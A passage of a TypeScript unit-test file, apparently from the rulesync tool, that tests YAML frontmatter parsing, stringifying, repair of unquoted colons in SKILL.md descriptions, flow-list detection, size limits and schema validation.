      expect(frontmatter.blob).toEqual(new Uint8Array([104, 105]));
      expect(frontmatter["x,y"]).toBe("joined");
    });
  });

  describe("frontmatter splitting", () => {
    it.each([
      { name: "a byte order mark", content: "\uFEFF---\na: 1\n---\nBody", body: "Body" },
      { name: "CRLF line endings", content: "---\r\na: 1\r\n---\r\nBody\r\n", body: "Body\r\n" },
      {
        name: "a closing fence with trailing text",
        content: "---\na: 1\n--- x\nBody",
        body: " x\nBody",
      },
      { name: "a closing `----` line", content: "---\na: 1\n----\nBody", body: "-\nBody" },
      { name: "a blank line after the fence", content: "---\na: 1\n---\n\nBody", body: "\nBody" },
    ])("should split frontmatter with $name", ({ content, body }) => {
      const result = parseFrontmatter(content);

      expect(result.frontmatter).toEqual({ a: 1 });
      expect(result.body).toBe(body);
      expect(result.hasFrontmatter).toBe(true);
    });

    it("should take the rest of the file as the block when no fence closes it", () => {
      const result = parseFrontmatter("---\na: 1\nb: 2\n");

      expect(result.frontmatter).toEqual({ a: 1, b: 2 });
      expect(result.body).toBe("");
    });

    it("should read a comment-only block as empty frontmatter", () => {
      const result = parseFrontmatter("---\n# just a comment\n---\nBody");

      expect(result.frontmatter).toEqual({});
      expect(result.body).toBe("Body");
      expect(result.hasFrontmatter).toBe(true);
    });

    it("should read a scalar block as empty frontmatter", () => {
      expect(parseFrontmatter("---\njust text\n---\nBody").frontmatter).toEqual({});
    });

    it("should count an empty file as having empty frontmatter", () => {
      expect(parseFrontmatter("")).toEqual({ frontmatter: {}, body: "", hasFrontmatter: true });
    });

    it("should leave content without a fence untouched apart from a byte order mark", () => {
      expect(parseFrontmatter("\uFEFFtext\n---\na: 1\n---\n")).toEqual({
        frontmatter: {},
        body: "text\n---\na: 1\n---\n",
        hasFrontmatter: false,
      });
    });

    it("should write only the body when the frontmatter is empty", () => {
      expect(stringifyFrontmatter("Body", {})).toBe("Body\n");
      expect(stringifyFrontmatter("Body\n", { dropped: null })).toBe("Body\n");
    });

    it("should fold a long unbreakable value the way js-yaml 4 does", () => {
      // js-yaml 5 would leave this value plain; switching the default dump to
      // v5 would change existing files on regeneration.
      const value = "x".repeat(100);

      expect(stringifyFrontmatter("Body", { description: value })).toBe(
        `---\ndescription: >-\n  ${value}\n---\nBody\n`,
      );
      expect(
        stringifyFrontmatter("Body", { description: value }, { avoidBlockScalars: true }),
      ).toBe(`---\ndescription: ${value}\n---\nBody\n`);
    });

    it("should take the rest of the file as the block after a language fence nothing closes", () => {
      expect(parseFrontmatter("---yaml\na: 1\n")).toEqual({
        frontmatter: { a: 1 },
        body: "",
        hasFrontmatter: true,
      });
    });

    it("should read a null block as empty frontmatter", () => {
      expect(parseFrontmatter("---\n~\n---\nBody").frontmatter).toEqual({});
    });

    it("should end the output with exactly one added line break", () => {
      expect(stringifyFrontmatter("", { a: 1 })).toBe("---\na: 1\n---\n\n");
      expect(stringifyFrontmatter("Body", { a: 1 })).toBe("---\na: 1\n---\nBody\n");
      expect(stringifyFrontmatter("Body\n\n", { a: 1 })).toBe("---\na: 1\n---\nBody\n\n");
    });
  });
  describe("parseFrontmatterWithYamlRepair", () => {
    it("should recover a description whose unquoted value contains a colon", () => {
      // The exact shape the Agent Skills client guide names: valid to the
      // client that wrote it, a YAML syntax error to everyone else.
      const content = [
        "---",
        "name: pdf-processing",
        "description: Use this skill when: the user asks about PDFs",
        "---",
        "",
        "Body content",
      ].join("\n");

      expect(() => parseFrontmatter(content, "SKILL.md")).toThrow();

      const { frontmatter, body, hasFrontmatter } = parseFrontmatterWithYamlRepair(
        content,
        "SKILL.md",
      );

      expect(frontmatter.name).toBe("pdf-processing");
      expect(frontmatter.description).toBe("Use this skill when: the user asks about PDFs");
      expect(body.trim()).toBe("Body content");
      expect(hasFrontmatter).toBe(true);
    });

    it("should parse valid frontmatter exactly as the plain parser does", () => {
      const content = ["---", "name: valid", "homepage: https://example.com", "---", "Body"].join(
        "\n",
      );

      expect(parseFrontmatterWithYamlRepair(content, "SKILL.md")).toEqual(
        parseFrontmatter(content, "SKILL.md"),
      );
    });

    it("should recover a CRLF file without corrupting its line endings", () => {
      const content = [
        "---",
        "name: crlf",
        "description: Use when: the file has Windows line endings",
        "---",
        "Body",
      ].join("\r\n");

      const { frontmatter } = parseFrontmatterWithYamlRepair(content, "SKILL.md");

      expect(frontmatter.description).toBe("Use when: the file has Windows line endings");
    });

    it("should quote only the offending value and leave the rest of the block alone", () => {
      const content = [
        "---",
        "name: quoting",
        'title: "already: quoted"',
        "description: Use when: a colon appears",
        "list: [a, b]",
        "---",
        "Body",
      ].join("\n");

      const { frontmatter } = parseFrontmatterWithYamlRepair(content, "SKILL.md");

      expect(frontmatter.title).toBe("already: quoted");
      expect(frontmatter.description).toBe("Use when: a colon appears");
      expect(frontmatter.list).toEqual(["a", "b"]);
    });

    it("should report the original error when quoting cannot fix the file", () => {
      // Bad indentation, not an unquoted colon. Nothing is rewritten, so the
      // message the user sees is the one that describes the real problem.
      const content = ["---", "name: broken", "  stray: indentation", "---", "Body"].join("\n");

      expect(() => parseFrontmatterWithYamlRepair(content, "SKILL.md")).toThrow(
        /Failed to parse frontmatter in SKILL\.md/,
      );
    });

    it("should leave nested entries alone rather than guess at their meaning", () => {
      // A nested value is not the failure this repair exists for, and rewriting
      // one would change a mapping the author may have meant.
      const content = [
        "---",
        "name: nested",
        "metadata:",
        "  note: Use when: a colon appears",
        "---",
        "Body",
      ].join("\n");

      expect(() => parseFrontmatterWithYamlRepair(content, "SKILL.md")).toThrow();
    });

    it("should report the recovery so the file still gets fixed at the source", () => {
      const warnSpy = vi.spyOn(fallbackLogger, "warn").mockImplementation(() => {});
      const content = ["---", "description: Use when: a colon appears", "---", "Body"].join("\n");

      try {
        parseFrontmatterWithYamlRepair(content, "SKILL.md");

        expect(warnSpy).toHaveBeenCalledWith(
          expect.stringContaining("Recovered malformed YAML frontmatter in SKILL.md"),
        );
      } finally {
        warnSpy.mockRestore();
      }
    });

    it("should stay quiet when the caller only probes the file for ownership", () => {
      // An ownership probe parses the same file the loader parses moments
      // later; warning twice about one file says nothing the first did not.
      const warnSpy = vi.spyOn(fallbackLogger, "warn").mockImplementation(() => {});
      const content = ["---", "description: Use when: a colon appears", "---", "Body"].join("\n");

      try {
        const result = parseFrontmatterWithYamlRepair(content, "SKILL.md", { quiet: true });

        expect(result.frontmatter.description).toBe("Use when: a colon appears");
        expect(warnSpy).not.toHaveBeenCalled();
      } finally {
        warnSpy.mockRestore();
      }
    });

    it("should repair a value padded with a long run of spaces without stalling", () => {
      // Scanning for an inline comment with `/\s+#.*$/` backtracks from every
      // starting position when no `#` follows, which turns a padded value into
      // minutes of CPU time. Any file whose first parse fails reaches it.
      const warnSpy = vi.spyOn(fallbackLogger, "warn").mockImplementation(() => {});
      const padded = `Use when: a colon appears${" ".repeat(200_000)}`;
      const content = ["---", `description: ${padded}`, "unclosed: [", "---", "Body"].join("\n");

      try {
        const startedAt = performance.now();
        expect(() => parseFrontmatterWithYamlRepair(content, "SKILL.md")).toThrow();
        // The linear scan takes single-digit milliseconds here; the quadratic one
        // took over 20 seconds. The bound is loose enough for a busy CI runner
        // and still fails long before the suite timeout would.
        expect(performance.now() - startedAt).toBeLessThan(2_000);
      } finally {
        warnSpy.mockRestore();
      }
    }, 30_000);

    it("should stay quiet when the content parses without help", () => {
      const warnSpy = vi.spyOn(fallbackLogger, "warn").mockImplementation(() => {});
      const content = ["---", "description: A plain value", "---", "Body"].join("\n");

      try {
        parseFrontmatterWithYamlRepair(content, "SKILL.md");

        expect(warnSpy).not.toHaveBeenCalled();
      } finally {
        warnSpy.mockRestore();
      }
    });

    it("should not rewrite body text when the closing delimiter shares its line", () => {
      // The splitter ends the block at the first `\n---`, whatever follows it on
      // that line, so everything after is body and must be passed through.
      const content = "---\nname: a: b\n---more\ndescription: c: d\n---\nbody\n";

      const result = parseFrontmatterWithYamlRepair(content, "SKILL.md");

      expect(result.frontmatter.name).toBe("a: b");
      expect(result.body).toContain("description: c: d");
      expect(result.body).not.toContain('description: "c: d"');
    });

    it("should not fold an inline comment into a repaired value", () => {
      // A plain scalar ends at ` #`. Quoting the comment along with the value
      // would turn a disabled tool in `allowed-tools` into an enabled one,
      // because that field is read back as a space-separated list.
      const content = [
        "---",
        "name: commented # note: keep lowercase",
        "description: Use this skill when: the user asks about PDFs",
        "allowed-tools: Read # TODO: add Bash later",
        "---",
        "Body",
      ].join("\n");

      const result = parseFrontmatterWithYamlRepair(content, "SKILL.md");

      expect(result.frontmatter.name).toBe("commented");
      expect(result.frontmatter.description).toBe("Use this skill when: the user asks about PDFs");
      expect(result.frontmatter["allowed-tools"]).toBe("Read");
    });

    it("should cut a repaired value at an inline comment even when that loses text", () => {
      // ` #` starts a comment in a plain scalar, so this is what YAML itself
      // reads. Keeping the tail instead would let a comment on `allowed-tools`
      // grant a permission it had disabled, which is the worse failure.
      const content = ["---", "description: Use when: issue #42 is open", "---", "Body"].join("\n");

      const result = parseFrontmatterWithYamlRepair(content, "SKILL.md");

      expect(result.frontmatter.description).toBe("Use when: issue");
    });

    it("should say in the warning that an inline comment was left out", () => {
      // A silently shortened description is hard to notice, so the warning has
      // to name the reason the value got shorter.
      const content = ["---", "description: Use when: issue #42 is open", "---", "Body"].join("\n");
      const warnSpy = vi.spyOn(fallbackLogger, "warn").mockImplementation(() => {});

      try {
        parseFrontmatterWithYamlRepair(content, "SKILL.md");

        expect(warnSpy).toHaveBeenCalledWith(
          expect.stringContaining("was read as a YAML comment and left out of the value"),
        );
      } finally {
        warnSpy.mockRestore();
      }
    });

    it("should not mention comments when nothing was left out", () => {
      const content = ["---", "description: Use when: reviewing", "---", "Body"].join("\n");
      const warnSpy = vi.spyOn(fallbackLogger, "warn").mockImplementation(() => {});

      try {
        parseFrontmatterWithYamlRepair(content, "SKILL.md");

        expect(warnSpy).toHaveBeenCalledWith(
          expect.not.stringContaining("was read as a YAML comment"),
        );
      } finally {
        warnSpy.mockRestore();
      }
    });

    it("should keep reporting the same malformed content on a second parse", () => {
      // gray-matter, which rulesync used before, cached a file before parsing
      // it, so a throw left an entry whose data was empty and whose content was
      // the unparsed file; the second parse returned that quietly. Pin that a
      // repeated parse keeps failing.
      const content = ["---", "name: broken", "  stray: indentation", "---", "Body"].join("\n");

      expect(() => parseFrontmatter(content, "SKILL.md")).toThrow();
      expect(() => parseFrontmatter(content, "SKILL.md")).toThrow();
      expect(() => parseFrontmatterWithYamlRepair(content, "SKILL.md")).toThrow();
    });

    it("should pass a file without frontmatter straight through", () => {
      const content = "Just a body, no frontmatter.";

      expect(parseFrontmatterWithYamlRepair(content)).toEqual(parseFrontmatter(content));
    });
  });
});

describe("exceedsFrontmatterSizeLimitAfterQuoting", () => {
  it("is true when more characters than the limit are not whitespace", () => {
    expect(
      exceedsFrontmatterSizeLimitAfterQuoting(
        `description: ${"x".repeat(MAX_FRONTMATTER_RAW_CHARS)}`,
      ),
    ).toBe(true);
  });

  it("is false for a block within the limit", () => {
    expect(exceedsFrontmatterSizeLimitAfterQuoting("globs: *.ts")).toBe(false);
  });

  it("is false when blanks the quoting drops make up the excess", () => {
    expect(
      exceedsFrontmatterSizeLimitAfterQuoting(
        `globs: *.ts${" ".repeat(MAX_FRONTMATTER_RAW_CHARS)}`,
      ),
    ).toBe(false);
  });
});

describe("isSingleLineFlowListValue", () => {
  it("accepts a whole flow list, with or without a trailing comment", () => {
    expect(isSingleLineFlowListValue('["*.ts", "*.md"]')).toBe(true);
    expect(isSingleLineFlowListValue('["*.ts"] # note')).toBe(true);
    expect(isSingleLineFlowListValue("[]")).toBe(true);
  });

  it("rejects character-class globs and other values YAML does not read as a list", () => {
    expect(isSingleLineFlowListValue("[a-z]/**/[0-9]")).toBe(false);
    expect(isSingleLineFlowListValue("[abc]*.ts,src/[x]")).toBe(false);
    expect(isSingleLineFlowListValue("[*.ts, *.md]")).toBe(false);
    expect(isSingleLineFlowListValue("[a]: b")).toBe(false);
    expect(isSingleLineFlowListValue("[abc")).toBe(false);
    expect(isSingleLineFlowListValue("*.ts")).toBe(false);
  });

  it("agrees with the parser that reads the frontmatter block on tagged values", () => {
    // js-yaml 4 and 5 disagree on these; the answer has to be the one the
    // frontmatter is read with, or a value called a list fails the whole parse.
    for (const value of [
      "[!!binary YQ==]",
      "[!!set {a}]",
      "[!!str]",
      "[!!timestamp 2001-01-01]",
      '["*.ts", "*.md"]',
    ]) {
      const parse = (): unknown =>
        parseFrontmatter(`---\nglobs: ${value}\n---\n`).frontmatter.globs;
      if (isSingleLineFlowListValue(value)) {
        expect(Array.isArray(parse()), value).toBe(true);
      } else {
        expect(parse, value).toThrow();
      }
    }
    expect(isSingleLineFlowListValue("[!!binary YQ==]")).toBe(true);
    expect(isSingleLineFlowListValue("[!!str]")).toBe(false);
  });

  it("does not hand YAML a value longer than the frontmatter block may be", () => {
    const items = Array.from({ length: MAX_FRONTMATTER_RAW_CHARS / 2 }, () => "a");
    const value = `[${items.join(",")}]`;

    expect(value.length).toBeGreaterThan(MAX_FRONTMATTER_RAW_CHARS);
    expect(isSingleLineFlowListValue(value)).toBe(false);
  });
});

describe("isSingleLineStringListValue", () => {
  it("accepts a one-line flow list of strings only", () => {
    expect(isSingleLineStringListValue('["*.ts", "*.md"]')).toBe(true);
    expect(isSingleLineStringListValue("[src/**, docs/**]")).toBe(true);
    expect(isSingleLineStringListValue("[]")).toBe(true);
    // A null item is dropped by parseFrontmatter, so it does not spoil the list.
    expect(isSingleLineStringListValue("[a, null]")).toBe(true);
    expect(isSingleLineStringListValue("[a, ~]")).toBe(true);
    expect(isSingleLineStringListValue("[null]")).toBe(true);
  });

  it("refuses a list with an item YAML does not read as a string", () => {
    expect(isSingleLineStringListValue("[1]")).toBe(false);
    expect(isSingleLineStringListValue('["*.ts", true]')).toBe(false);
    expect(isSingleLineStringListValue("[!!binary YQ==]")).toBe(false);
    expect(isSingleLineStringListValue("[[a]]")).toBe(false);
  });

  it("refuses what is not a flow list at all", () => {
    expect(isSingleLineStringListValue("[a-z]*.ts")).toBe(false);
    expect(isSingleLineStringListValue("*.ts")).toBe(false);
  });
});

describe("isMarkdownFrontmatterBlock", () => {
  it.each([
    ["---\n# Review\n...\n---\nbody"],
    ["---\n# description: x\n---\nbody"],
    ["---\nRead the diff first.\n---\nbody"],
    ["---\n- one\n- two\n---\nbody"],
  ])("reads %j as Markdown", (content) => {
    expect(isMarkdownFrontmatterBlock(content)).toBe(true);
  });

  it.each([
    ["---\ndescription: x\n---\nbody"],
    ["---\ndescription:\n---\nbody"],
    ["---\ndescription: ~\n---\nbody"],
    ["---\n{}\n---\nbody"],
    ["---\nnull\n---\nbody"],
    ["---\n~\n---\nbody"],
    ["---\n__proto__: x\n---\nbody"],
    ["---\n\n---\nbody"],
    ["---\n---\nbody"],
    ["body"],
  ])("reads %j as frontmatter or no block", (content) => {
    expect(isMarkdownFrontmatterBlock(content)).toBe(false);
  });
});

describe("isFlowListValue", () => {
  it("accepts a whole flow list and the first line of a multi-line one", () => {
    expect(isFlowListValue('["*.ts", "*.md"]')).toBe(true);
    expect(isFlowListValue("[")).toBe(true);
    expect(isFlowListValue('["*.ts",')).toBe(true);
    expect(isFlowListValue('["a]",')).toBe(true);
  });

  it("rejects character-class globs and values that do not start with a bracket", () => {
    expect(isFlowListValue("[abc]*.ts")).toBe(false);
    expect(isFlowListValue("[a-z]/**/[0-9]")).toBe(false);
    expect(isFlowListValue("src/[x]")).toBe(false);
  });
});

describe("validateFrontmatterSchema", () => {
  const schema = v.looseObject({ description: v.string() });

  it("returns success when the frontmatter matches the schema", () => {
    expect(
      validateFrontmatterSchema({
        schema,
        frontmatter: { description: "ok", extra: 1 },
        relativeDirPath: ".rulesync/commands",
        relativeFilePath: "a.md",
      }),
    ).toEqual({ success: true, error: null });
  });

  it("returns an error naming the file when the frontmatter does not match", () => {
    const result = validateFrontmatterSchema({
      schema,
      frontmatter: { description: 1 },
      relativeDirPath: ".rulesync/commands",
      relativeFilePath: "a.md",
    });

    expect(result.success).toBe(false);
    expect(result.error).toBeInstanceOf(Error);
    expect(
      result.error?.message.startsWith(
        `Invalid frontmatter in ${join(".rulesync/commands", "a.md")}: `,
      ),
    ).toBe(true);
    expect(result.error?.message).toContain("description");
  });

  it("validates an undefined frontmatter against the schema", () => {
    const result = validateFrontmatterSchema({
      schema,
      frontmatter: undefined,
      relativeDirPath: ".",
      relativeFilePath: "a.md",
    });

    expect(result.success).toBe(false);
  });
});

describe("inspectFrontmatterFence", () => {
  it("reads the fence the way parseFrontmatter splits the block", () => {
    expect(inspectFrontmatterFence("Body only")).toBeUndefined();
    expect(inspectFrontmatterFence("----\nnot a fence\n----")).toBeUndefined();
    expect(inspectFrontmatterFence("---\na: 1\n---\nBody")).toEqual({
      language: "",
      yaml: true,
      closed: true,
    });
    expect(inspectFrontmatterFence("\uFEFF---yaml\r\na: 1\r\n---\r\nBody")).toEqual({
      language: "yaml",
      yaml: true,
      closed: true,
    });
    expect(inspectFrontmatterFence("---json\n{}\n---\nBody")).toEqual({
      language: "json",
      yaml: false,
      closed: true,
    });
    // An empty block closes on the fence line's own line break.
    expect(inspectFrontmatterFence("---\n---\nBody")?.closed).toBe(true);
    expect(inspectFrontmatterFence("---\na: 1\nBody")?.closed).toBe(false);
    expect(inspectFrontmatterFence("---")?.closed).toBe(false);
  });

  it("agrees with parseFrontmatter on whether a block is closed", () => {
    for (const content of ["---\na: 1\n---\nBody", "---\na: 1\nb: 2", "---yaml \na: 1\n--- x\nB"]) {
      const closed = inspectFrontmatterFence(content)?.closed;
      // An unclosed block takes the rest of the file and leaves the body empty.
      expect(parseFrontmatter(content).body === "").toBe(!closed);
    }
  });
});
